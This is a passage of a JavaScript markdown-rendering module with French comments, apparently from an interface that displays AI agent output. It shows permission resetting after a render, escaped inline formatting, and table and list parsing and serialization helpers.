    // Reposé à null quoi qu'il arrive : une exception au milieu d'un rendu
    // laisserait sinon l'autorisation ouverte pour le rendu suivant, qui peut
    // très bien être un message d'agent.
    mdImageBase = null;
    mdAgentFiles = null;
    mdHardBreaks = true;
  }
}

window.renderMarkdown = renderMarkdown;
window.showRemoteMarkdownImage = showRemoteMarkdownImage;
window.splitMarkdownBlocks = splitMarkdownBlocks;
window.decorateMarkdown = decorateMarkdown;

/** Habille une portion de ligne (gras, code, liens…) sans en faire un bloc.
 *  Échappe lui-même : l'appelant ne peut pas l'oublier — c'est la seule
 *  garantie qui tienne quand le texte vient d'un agent ou d'un fichier lu. */
window.decorateMarkdownInline = (text) => decorateInline(mdEscape(String(text ?? "")));

/**
 * Grammaire des tableaux, exposée pour que l'éditeur n'en réécrive pas une
 * seconde de son côté : les deux doivent lire et écrire exactement la même
 * chose, sinon un tableau édité cesserait de s'afficher comme il s'affichait.
 *
 * Rend null si la source n'est pas un tableau.
 */
window.parseMarkdownTable = (source) => {
  const lines = String(source ?? "").split("\n").filter((line) => line.trim());
  if (lines.length < 2 || !lines[1].includes("-") || !TABLE_ALIGN_RE.test(lines[1])) return null;

  const header = splitRow(lines[0]);
  const align = splitRow(lines[1]).map(alignOf);
  const rows = lines.slice(2).map(splitRow);

  // Grille rectangulaire : une ligne plus courte est complétée, une ligne plus
  // longue élargit le tableau. Un éditeur répare ce qu'il ouvre plutôt que de
  // perdre en silence une cellule que quelqu'un avait écrite.
  const width = Math.max(header.length, ...rows.map((row) => row.length), 1);
  const pad = (row) => Array.from({ length: width }, (_, i) => row[i] ?? "");
  return { header: pad(header), align: pad(align).map((a) => a || null), rows: rows.map(pad) };
};

window.serializeMarkdownTable = (table) => {
  // Une cellule tient sur une ligne, et sa barre verticale s'échappe : sans
  // ça, la ranger dans le tableau la couperait en deux à la relecture.
  const cell = (text) => String(text ?? "").replace(/\r?\n/g, " ").replace(/\|/g, "\\|").trim();
  const row = (cells) => `| ${cells.map(cell).join(" | ")} |`;
  const marker = (a) => (a === "center" ? ":---:" : a === "right" ? "---:" : a === "left" ? ":---" : "---");
  return [row(table.header), `| ${table.align.map(marker).join(" | ")} |`, ...table.rows.map(row)].join("\n");
};

/** Décompose une ligne de liste, ou renvoie null. Exposé pour que l'éditeur
 *  puisse poursuivre une liste sans réécrire la grammaire de son côté. */
window.matchListLine = (line) => {
  const match = String(line ?? "").match(LIST_LINE_RE);
  if (!match) return null;
  return { indent: match[1], marker: match[2], space: match[3], content: match[4] };
};
